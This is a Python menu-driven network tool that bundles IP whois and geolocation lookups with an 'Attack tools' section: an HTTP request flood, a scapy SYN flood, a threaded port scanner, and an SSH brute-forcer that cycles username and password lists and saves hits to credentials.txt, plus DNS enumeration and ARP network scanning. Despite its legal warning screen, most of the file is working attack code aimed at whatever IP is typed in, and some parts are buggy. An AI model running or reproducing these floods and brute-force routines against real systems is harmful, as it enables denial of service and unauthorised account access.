print("Loading...")

import os
import requests
import ipaddress
import socket
import json
import threading
import time
from queue import Queue

try:
    import paramiko
    SSH_allowed = True
except (ModuleNotFoundError, ImportError, ImportWarning)as e:
    print(e)
    input("! - Install paramiko for SSH.\n[PRESS ENTER]")
    SSH_allowed = False

try:
    from scapy.all import *
    SYN_allowed = True
except:
    print(e)
    input("! - Install scapy & npcap for SYN DoS.\n[PRESS ENTER]")
    SYN_allowed = False

try:
    import dns.resolver
    DNSE_allowed = True
except:
    print(e)
    input("! - Install dnspython for DNS enumeration.\n[PRESS ENTER]")
    DNSE_allowed = False

class UI:
    def logo():
        print('               \033[97m/$$$$$$ /$$$$$$$\033[0m                     \033[38;5;196m/$$\033[0m       \033[38;5;196m/$$\033[0m            \033[38;5;196m/$$$$$$ \033[0m')
        print('              \033[97m|_  $$_/| $$__  $$\033[0m                   \033[38;5;202m| $$\033[0m      \033[38;5;202m|__/\033[0m           \033[38;5;202m/$$__  $$\033[0m')
        print('\033[38;5;226m /$$$$$$/$$$$\033[0m   | $$  | $$  \\ $$\033[0m \033[38;5;226m/$$$$$$$  /$$$$$$$| $$$$$$$  /$$  /$$$$$$ | $$  \\__/\033[0m')
        print('\033[38;5;154m| $$_  $$_  $$\033[0m  | $$  | $$$$$$$/\033[0m\033[38;5;154m/$$_____/ /$$_____/| $$__  $$| $$ /$$__  $$| $$$$\033[0m    ')
        print('\033[38;5;46m| $$ \\ $$ \\ $$\033[0m  | $$  | $$____/\033[0m\033[38;5;46m|  $$$$$$ | $$      | $$  \\ $$| $$| $$$$$$$$| $$_/\033[0m    ')
        print('\033[38;5;51m| $$ | $$ | $$\033[0m  | $$  | $$\033[0m      \033[38;5;51m\\____  $$| $$      | $$  | $$| $$| $$_____/| $$\033[0m      ')
        print('\033[38;5;27m| $$ | $$ | $$ \033[0m/$$$$$$| $$\033[0m      \033[38;5;27m/$$$$$$$/|  $$$$$$$| $$  | $$| $$|  $$$$$$$| $$\033[0m      ')
        print('\033[38;5;129m|__/ |__/ |__/\033[0m|______/|__/\033[0m     \033[38;5;129m|_______/  \\_______/|__/  |__/|__/ \\_______/|__/\033[0m      ')

        print("\nThe Python IP tool   |  v1.01")
    def hr(length=85):
        rainbow_line = ''
        
        for i in range(length):
            hue = (i / length) * 360
            h = hue / 60
            c = 1.0
            x = 1.0 - abs(h % 2 - 1)
            if h < 1:
                r, g, b = c, x, 0
            elif h < 2:
                r, g, b = x, c, 0
            elif h < 3:
                r, g, b = 0, c, x
            elif h < 4:
                r, g, b = 0, x, c
            elif h < 5:
                r, g, b = x, 0, c
            else:
                r, g, b = c, 0, x
            r, g, b = int(r * 255), int(g * 255), int(b * 255)
            color = f'\033[38;2;{r};{g};{b}m'
            rainbow_line += f'{color}*'
        print(rainbow_line + '\033[0m')

def clear(): os.system("cls" if os.name == "nt" else "clear")

def ddos(ip):
    while True:
        requests.get(ip)

def gen_data(data):
    return json.loads(data)

class InfoTools:
    class whois:
        def whoisAPI(ip_address, whois_server="whois.iana.org", port=43):
            try:
                ipaddress.ip_address(ip_address)
                with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
                    s.settimeout(10)
                    s.connect((whois_server, port))
                    query = f"{ip_address}\r\n"
                    s.sendall(query.encode())
                    response = b""
                    while True:
                        data = s.recv(4096)
                        if not data:
                            break
                        response += data
                    return response.decode('utf-8', errors='ignore')
            except Exception as e:
                return f"Error: {str(e)}"
        def iana():
            while True:
                clear()
                UI.logo()
                UI.hr()
                print("IANA WHOIS")
                print("----------")
                print(" * -  IP Address")
                print(" B -  Back\n")
                choice = input(" ")
                if choice.lower() == "b":
                    return
                else:
                    clear()
                    print(InfoTools.whois.whoisAPI(choice))
                    input()
        def ripe():
            while True:
                clear()
                UI.logo()
                UI.hr()
                print("RIPE WHOIS")
                print("----------")
                print(" * -  IP Address")
                print(" B -  Back\n")
                choice = input(" ")
                if choice.lower() == "b":
                    return
                else:
                    clear()
                    print(InfoTools.whois.whoisAPI(choice, "whois.ripe.net"))
                    input()
        def menu():
            while True:
                clear()
                UI.logo()
                UI.hr()
                print(" IP Whois")
                print("----------")
                print(" 1 -  IANA Database")
                print(" 2 -  RIPE Database")
                print(" B -  Back\n")
                choice = input(" ")
                if choice.lower() in ["1","2","3","b"]:
                    if choice == "1":
                        InfoTools.whois.iana()
                    elif choice == "2":
                        InfoTools.whois.ripe()
                    elif choice == "b":
                        return
    def geolocate():
        while True:
            clear()
            UI.logo()
            UI.hr()
            print("Geolocator")
            print("----------")
            print(" * -  IP Address")
            print(" B -  Back\n")
            choice = input(" ")
            if choice.lower() == "b":
                return
            else:
                try:
                    formatted = ""
                    data = InfoTools.ipinfoAPI(choice)
                    formatted += data["city"] + ", "
                    formatted += data["region"] + " ("
                    formatted += data["postal"] + ")"
                    input(formatted)
                except:
                    input("Not A Valid IP")
    def providers():
        while True:
            clear()
            UI.logo()
            UI.hr()
            print("Providers")
            print("----------")
            print(" * -  IP Address")
            print(" B -  Back\n")
            choice = input(" ")
            if choice.lower() == "b":
                return
            else:
                try:
                    formatted = ""
                    data = InfoTools.ipinfoAPI(choice)
                    formatted += data["hostname"] + " ("
                    formatted += data["org"] + ")"
                    input(formatted)
                except:
                    input("Not A Valid IP")
        
    def ipinfoAPI(ip):
        # https://ipinfo.io/%ipaddress%/%format%
        try:
            return gen_data(requests.get("https://ipinfo.io/"+str(ip)+"/json").text)
        except:
            return "Not A Valid IP"
        
    def menu():
        while True:
            clear()
            UI.logo()
            UI.hr()
            print("Info Tools")
            print("----------")
            print(" 1 -  IP geolocate")
            print(" 2 -  IP providers")
            print(" 3 -  IP whois")
            print(" B -  Back\n")
            choice = input(" ")
            if choice.lower() in ["1","2","3","b"]:
                if choice == "1":
                    InfoTools.geolocate()
                elif choice == "2":
                    InfoTools.providers()
                elif choice == "3":
                    InfoTools.whois.menu()
                elif choice == "b":
                    return

class AttackTools:
    class ssh:
        def sshHelper(hostname, username, password):
            client = paramiko.SSHClient()
            client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            try:
                client.connect(hostname=hostname, username=username, password=password, timeout=3)
            except socket.timeout:
                print(f"[!] Host: {hostname} is unreachable, timed out.")
                return False
            except paramiko.AuthenticationException:
                print(f"[!] Invalid credentials for {username}:{password}")
                return False
            except paramiko.SSHException:
                print(f"[*] Quota exceeded, retrying with delay...")
                time.sleep(60)
                return AttackTools.ssh.sshHelper(hostname, username, password)
            else:
                print(f"\n[+] Found combo: {username}@{hostname}, {password}")
                return True

        def bruteforce(userl, ip, passl):
            userlist = open(userl).read().splitlines()
            passlist = open(passl).read().splitlines()
            for password in passlist:
                for user in userlist:
                    if AttackTools.ssh.sshHelper(ip, user, password):
                        print(f"{user}@{ip}:  {password}")
                        open("credentials.txt", "w").write(f"{user}@{ip}:  {password}")
                        break

        def menu():
            while True:
                clear()
                UI.logo()
                UI.hr()
                print("SSH Bruteforce")
                print("--------------")
                if not SSH_allowed:
                    input("! - Install paramiko for SSH.\n[PRESS ENTER]")
                    return
                print(" * -  IP Address")
                print(" B -  Back\n")
                print("\n > SSH Bruteforcing can be\n   easily detected and fail2ban.")
                choice = input(" ")
                if choice.strip().lower() == "b":
                    return
                else:
                    paslist = input("Password List (file): ")
                    usrlist = input("Username List (file): ")
                    print("Starting Scan...")
                    AttackTools.ssh.bruteforce(usrlist, choice, paslist)
                    input("Written to credentials.txt")

    def synDos():
        while True:
            clear()
            UI.logo()
            UI.hr()
            print("SYN DoS")
            print("----------")
            if SYN_allowed:
                print(" * -  IP Address")
                print(" B -  Back\n")
                choice = input(" ")
                choice2 = input("Port: ")
                if choice.lower() == "b":
                    return
                else:
                    print("Press ^C to stop.")
                    AttackTools.dos.SYNhelper(choice, choice2)
                    input()
            else:
                input("! - Install scapy & npcap for SYN.\n[PRESS ENTER]")
                return
            
    def ddosMenu():
        while True:
            clear()
            UI.logo()
            UI.hr()
            print("dDOS an IP")
            print("----------")
            print(" * -  IP Address")
            print(" B -  Back\n")
            choice = input(" ")
            if choice.lower() == "b":
                return
            else:
                
                print("Press ^C to stop")
                ddos(choice, "http")

    class dos:
        def ddos(ip, protocal):
            try:
                while True:
                    requests.get(protocal+"://"+ip)
            except KeyboardInterrupt:
                return
        def SYNhelper(ip, port=80):
            route = conf.route.route(ip)
            iface = route[0]
            gateway_ip = route[2]
            gateway_mac = getmacbyip(gateway_ip)
            if gateway_mac is None:
                raise RuntimeError("Could not resolve gateway MAC")
            eth = Ether(dst=gateway_mac)
            ip = IP(dst=ip)
            tcp = TCP(sport=RandShort(), dport=port, flags="S")
            raw = Raw(b"X" * 1024)
            packet = eth / ip / tcp / raw
            sendp(packet, iface=iface, loop=1, verbose=1)
    def port_scanner(target, start_port=1, end_port=66536, threads=100):
        port_queue = Queue()
        open_ports = []
        lock = threading.Lock()
        def scan_port(target_ip, port):
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(1)
                result = sock.connect_ex((target_ip, port))
                if result == 0:
                    with lock:
                        open_ports.append(port)
                        try:
                            service = socket.getservbyport(port)
                            print(f"[+] Port {port} is open - Service: {service}")
                        except:
                            print(f"[+] Port {port} is open")
                sock.close()
            except socket.error:
                pass
        def worker(target_ip):
            while not port_queue.empty():
                port = port_queue.get()
                scan_port(target_ip, port)
                port_queue.task_done()
        try:
            target_ip = socket.gethostbyname(target)
            print(f"Resolved to IP: {target_ip}\n")
        except socket.gaierror:
            print(f"Error: Could not resolve hostname {target}")
            return []
        for port in range(start_port, end_port + 1):
            port_queue.put(port)
        thread_list = []
        for _ in range(min(threads, end_port - start_port + 1)):
            t = threading.Thread(target=worker, args=(target_ip,))
            t.daemon = True
            t.start()
            thread_list.append(t)
        for t in thread_list:
            t.join()
        print("\n" + "-" * 50)
        if open_ports:
            open_ports.sort()
            print(f"\nTotal open ports found: {len(open_ports)}")
            print(f"Open ports: {open_ports}")
        else:
            print("\nNo open ports found in the specified range.")
        return open_ports
    def portScan():
        while True:
            clear()
            UI.logo()
            UI.hr()
            print("Scan Ports")
            print("----------")
            print(" * -  IP Address")
            print(" B -  Back\n")
            print("\n > You cannot stop\n   the port scanning.")
            choice = input(" ")
            if choice.lower() == "b":
                return
            else:
                print("Starting Scan...")
                AttackTools.port_scanner(choice)
    def menu():
        while True:
            clear()
            UI.logo()
            UI.hr()
            print("Attack tools")
            print("------------")
            print(" 1 -  Simple DoS")
            print(" 2 -  SYN DoS")
            print(" 3 -  Port Scanner")
            print(" 4 -  SSH Bruteforce")
            print(" B -  Back\n")
            choice = input(" ")
            if choice.lower() in ["1","2","3","4","b"]:
                if choice == "1":
                    AttackTools.ddosMenu()
                elif choice == "2":
                    AttackTools.synDos()
                elif choice == "3":
                    AttackTools.portScan()
                elif choice == "4":
                    AttackTools.ssh.menu()
                elif choice == "b":
                    return

class TargetTools:
    class dns:
        def dnsEnumHelper(site):
            record_types = ["A", "CNAME", "MX", "NS", "SOA", "SRV", "TXT", "CERT", "RP", "RT"]
            resolver = dns.resolver.Resolver()
            for record_type in record_types:
                try:
                    answers = resolver.resolve(site, record_type)
                except dns.resolver.NoAnswer:
                    continue
                print(f"----------------\n{record_type}:\n")
                for rdata in answers:
                    print(f" {rdata}")

        def menu():
            while True:
                clear()
                UI.logo()
                UI.hr()
                print("DNS Enum.")
                print("----------")
                if DNSE_allowed:
                    print(" * -  Web Address")
                    print(" B -  Back\n")
                    choice = input(" ")
                    if choice.lower() == "b":
                        return
                    else:
                        TargetTools.dns.dnsEnumHelper(choice)
                        input()
                else:
                    input("! - Install dnspython for DNS enumeration.\n[PRESS ENTER]")
                    return
            
    class scanLocalNet:
        def gatewayIP():
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            try:
                s.connect(('8.8.8.8', 80))
                local_ip = s.getsockname()[0]
            except:
                return None
            finally:
                s.close()
            octets = local_ip.split('.')
            return f"{octets[0]}.{octets[1]}.{octets[2]}.1"
        def menu():
            while True:
                clear()
                UI.logo()
                UI.hr()
                print("Scan Local")
                print("----------")
                print(" * -  Access Point")
                print(" B -  Back\n")
                print(" >  Detected: "+TargetTools.scanLocalNet.gatewayIP()+"/24")
                choice = input(" ")
                if choice.lower() == "b":
                    return
                else:
                    TargetTools.scanLocalNet.scanLocalNetHelper(choice)
                    input()
        def scanLocalNetHelper(subnet):
            arp = ARP(pdst=subnet)
            ether = Ether(dst="ff:ff:ff:ff:ff:ff")
            packet = ether/arp
            result = srp(packet, timeout=3, verbose=0)[0]
            clients = []

            for sent, received in result:
                clients.append({'ip': received.psrc, 'mac': received.hwsrc})

            print("Available devices in the network:")
            print("IP" + " "*18+"MAC")
            for client in clients:
                print("{:16}    {}".format(client['ip'], client['mac']))

    def menu():
        while True:
            clear()
            UI.logo()
            UI.hr()
            print("Find Targets")
            print("------------")
            print(" 1 -  DNS Enumeration")
            print(" 2 -  Scan local network")
            print(" B -  Back\n")
            choice = input(" ")
            if choice.lower() in ["1","2","b"]:
                if choice == "1":
                    TargetTools.dns.menu()
                if choice == "2":
                    TargetTools.scanLocalNet.menu()
                elif choice == "b":
                    return

def main_menu():
    while True:
        clear()
        UI.logo()
        UI.hr()
        print("Main Menu")
        print("---------")
        print(" 1 -  IP info tools")
        print(" 2 -  IP attack tools")
        print(" 3 -  Finding targets\n")
        print(" C -  Credits")
        print(" L -  LEGALS!")
        print(" Q -  Quit\n")
        choice = input(" ").lower()
        if choice in ["1","2","3","q","c","l"]:
            if choice == "1":
                InfoTools.menu()
            elif choice == "2":
                AttackTools.menu()
            elif choice == "3":
                TargetTools.menu()
            elif choice == "c":
                credits()
            elif choice == "q":
                exit(0)
            elif choice == "l":
                legals()

def credits():
    clear()
    UI.logo()
    UI.hr()
    print("Thanks To:\n\n")
    print("(SSH Bruteforce)  -  https://thepythoncode.com/article/brute-force-ssh-servers-using-paramiko-in-python")
    #print("(RDP Bruteforce)  -  https://github.com/explxx/RDP-bruteforce-")
    print("(SYN Flood)       -  https://thepythoncode.com/article/syn-flooding-attack-using-scapy-in-python")
    print("(Local Net Scan)  -  https://thepythoncode.com/article/building-network-scanner-using-scapy")
    # those didnt make it in are commented

    input()

def legals():
    clear()
    UI.logo()
    UI.hr()
    print("""============================================================
                     LEGAL WARNING
============================================================

THIS SOFTWARE CONTAINS NETWORK SECURITY TESTING FEATURES
THAT CAN BE ILLEGAL IF MISUSED.

THIS TOOL IS PROVIDED FOR EDUCATIONAL, DEFENSIVE SECURITY
RESEARCH, AND AUTHORIZED TESTING PURPOSES ONLY.

PROHIBITED USE INCLUDES (BUT IS NOT LIMITED TO):
- DENIAL OF SERVICE (DoS / DDoS) ATTACKS
- PORT SCANNING WITHOUT EXPLICIT AUTHORIZATION
- BRUTEFORCING SSH OR ANY SERVICE WITHOUT PERMISSION
- TARGETING SYSTEMS, NETWORKS, OR IPS YOU DO NOT OWN
- VIOLATING LOCAL, NATIONAL, OR INTERNATIONAL LAW

YOU MAY USE THIS SOFTWARE ONLY IF:
- YOU OWN THE TARGET SYSTEM, OR
- YOU HAVE EXPLICIT WRITTEN AUTHORIZATION TO TEST IT

UNAUTHORIZED USE MAY RESULT IN CRIMINAL PROSECUTION,
CIVIL LIABILITY, FINES, IMPRISONMENT, AND DEVICE SEIZURE.

THIS SOFTWARE IS PROVIDED "AS IS" WITH NO WARRANTY.
THE AUTHOR(S) ACCEPT NO LIABILITY FOR MISUSE OR DAMAGES.

BY CONTINUING, YOU CONFIRM THAT:
- YOU UNDERSTAND THE RISKS AND LEGAL IMPLICATIONS
- YOU ACCEPT FULL PERSONAL RESPONSIBILITY
- YOU HAVE LEGAL AUTHORITY FOR ALL TARGETS

IF YOU DO NOT AGREE, DO NOT USE THIS SOFTWARE.

============================================================""")

    input()

def main():
    while True:
        clear()
        UI.logo()
        UI.hr()
        #       BOLD         RED                  RESET        BOLD                                 RESET
        print("\033[1m" + "\033[31m" + "STOP" + "\033[0m" + "\033[1m" + "!!! THIS IS SERIOUS. " + "\033[0m")
        print("THIS PROGRAM CONTAINS POTENTIALLY UNLAWFUL FUNCTIONS.")
        print("DUE TO THIS, THERE IS LEGAL TERMS. IF YOU WOULD LIKE ")
        print("TO READ THEM, TYPE \"TERMS\". IF NOT, AND YOU ACCEPT")
        print("THE LEGAL TERMS OUTLINED FOR USING THIS FRAMEWORK - ")
        print("TYPE \"I ACCEPT\" TO CONTINUE. ANY ACTIONS TO TRY AND")
        print("CONTINUE WITHOUT ACCEPTING IS NOT PERMITTED AND IS ")
        print("OUTLINED AS CLEARLY UNLAWFUL. IF YOU DO NOT ACCEPT, ")
        print("LEAVE & DELETE THIS SOFTWARE IMMEDIATLEY.")
        item = input()
        if item.strip().lower() == "i accept":
            main_menu()
        elif item.strip().lower() == "terms":
            legals()

if __name__ == "__main__":
    try:
        main()
    except (KeyboardInterrupt, EOFError):
        clear()
        print("Goodbye!")